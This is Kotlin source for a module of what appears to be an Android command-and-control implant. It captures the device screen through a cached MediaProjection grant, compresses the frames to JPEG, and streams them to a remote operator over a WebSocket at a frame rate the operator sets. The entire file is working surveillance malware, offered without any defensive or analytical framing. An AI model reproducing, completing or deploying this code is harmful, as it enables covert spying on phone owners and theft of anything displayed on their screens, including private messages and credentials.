package com.c2.implant.modules

import android.content.Context
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.hardware.display.DisplayManager
import android.hardware.display.VirtualDisplay
import android.media.Image
import android.media.ImageReader
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.Handler
import android.os.HandlerThread
import android.util.Base64
import android.util.Log
import com.c2.implant.core.J
import com.c2.implant.net.WsClient
import kotlinx.serialization.json.JsonObject
import java.io.ByteArrayOutputStream
import java.util.concurrent.atomic.AtomicBoolean

object ProjectionCache {
    @Volatile var projection: MediaProjection? = null
}

class ScreenStreamModule : Module {
    override val name = "screen_stream"

    override suspend fun execute(ctx: Context, args: JsonObject): JsonObject {
        return when (J.str(args, "op") ?: "start") {
            "start" -> {
                val fps = J.int(args, "fps") ?: 3
                if (ProjectionCache.projection == null) {
                    Log.e("ScreenStreamer", "ProjectionCache.projection is NULL")
                    J.obj().put("status", "error")
                        .put("error", "no_projection").build()
                } else {
                    val ok = ScreenStreamer.start(ctx, fps)
                    if (ok) J.obj().put("status", "ok").put("op", "start").build()
                    else J.obj().put("status", "error")
                        .put("error", "screen_start_failed").build()
                }
            }
            "stop" -> {
                ScreenStreamer.stop()
                J.obj().put("status", "ok").put("op", "stop").build()
            }
            else -> J.obj().put("status", "error")
                .put("error", "unknown_op").build()
        }
    }

    companion object {
        fun setProjectionFromResult(ctx: Context, resultCode: Int, data: Intent) {
            try {
                val mpm = ctx.getSystemService(Context.MEDIA_PROJECTION_SERVICE)
                    as MediaProjectionManager
                ProjectionCache.projection = mpm.getMediaProjection(resultCode, data)
                Log.i("ScreenStreamer", "Projection cached successfully")
            } catch (e: Throwable) {
                Log.e("ScreenStreamer", "Failed to cache projection", e)
            }
        }
    }
}

object ScreenStreamer {
    private val running = AtomicBoolean(false)
    private var projection: MediaProjection? = null
    private var vd: VirtualDisplay? = null
    private var reader: ImageReader? = null
    private var thread: HandlerThread? = null
    private var seq = 0L
    private var minIntervalMs = 333L
    private var lastFrame = 0L
    private var width = 720
    private var height = 1280
    private var density = 320

    @Synchronized
    fun start(ctx: Context, fps: Int): Boolean {
        if (running.get()) return true

        val mp: MediaProjection = ProjectionCache.projection ?: run {
            Log.e("ScreenStreamer", "start: projection is null")
            return false
        }
        projection = mp

        minIntervalMs = (1000L / maxOf(1, fps))
        width = ctx.resources.displayMetrics.widthPixels
        height = ctx.resources.displayMetrics.heightPixels
        density = ctx.resources.displayMetrics.densityDpi

        val t = HandlerThread("screen-stream").also { it.start() }
        thread = t
        val h = Handler(t.looper)

        val ir = ImageReader.newInstance(width, height, PixelFormat.RGBA_8888, 2)
        reader = ir
        ir.setOnImageAvailableListener({ r ->
            val img = try { r.acquireLatestImage() } catch (_: Throwable) { null }
                ?: return@setOnImageAvailableListener
            try {
                val now = System.currentTimeMillis()
                if (now - lastFrame < minIntervalMs)
                    return@setOnImageAvailableListener
                lastFrame = now
                val jpeg = imageToJpeg(img, width, height, 60)
                    ?: return@setOnImageAvailableListener
                val payload = J.obj()
                    .put("seq", seq++)
                    .put("ts", now)
                    .put("data", Base64.encodeToString(jpeg, Base64.NO_WRAP))
                    .build()
                try { WsClient.get()?.send("screen_frame", payload) }
                catch (_: Throwable) {}
            } finally {
                try { img.close() } catch (_: Throwable) {}
            }
        }, h)

        try {
            vd = mp.createVirtualDisplay(
                "c2-screen",
                width,
                height,
                density,
                DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                ir.surface,
                null,
                h
            )
            Log.i("ScreenStreamer", "VirtualDisplay created ${width}x${height}")
        } catch (e: Throwable) {
            Log.e("ScreenStreamer", "createVirtualDisplay failed", e)
            return false
        }

        running.set(true)
        return true
    }

    private fun imageToJpeg(img: Image, w: Int, h: Int, quality: Int): ByteArray? {
        val plane = img.planes[0]
        val rowStride = plane.rowStride
        val pixelStride = plane.pixelStride
        val rowPadding = rowStride - pixelStride * w
        val bmp = Bitmap.createBitmap(
            w + rowPadding / pixelStride, h, Bitmap.Config.ARGB_8888)
        bmp.copyPixelsFromBuffer(plane.buffer)
        val cropped = Bitmap.createBitmap(bmp, 0, 0, w, h)
        val baos = ByteArrayOutputStream()
        cropped.compress(Bitmap.CompressFormat.JPEG, quality, baos)
        try { bmp.recycle() } catch (_: Throwable) {}
        if (cropped !== bmp) try { cropped.recycle() } catch (_: Throwable) {}
        return baos.toByteArray()
    }

    @Synchronized
    fun stop() {
        running.set(false)
        try { vd?.release() } catch (_: Throwable) {}
        vd = null
        try { reader?.close() } catch (_: Throwable) {}
        reader = null
        // Do NOT call projection.stop() here. It was created in
        // PermissionActivity. Calling stop() from another context throws
        // SecurityException on Android 14.
        // try { projection?.stop() } catch (_: Throwable) {}
        projection = null
        try { thread?.quitSafely() } catch (_: Throwable) {}
        thread = null
    }
}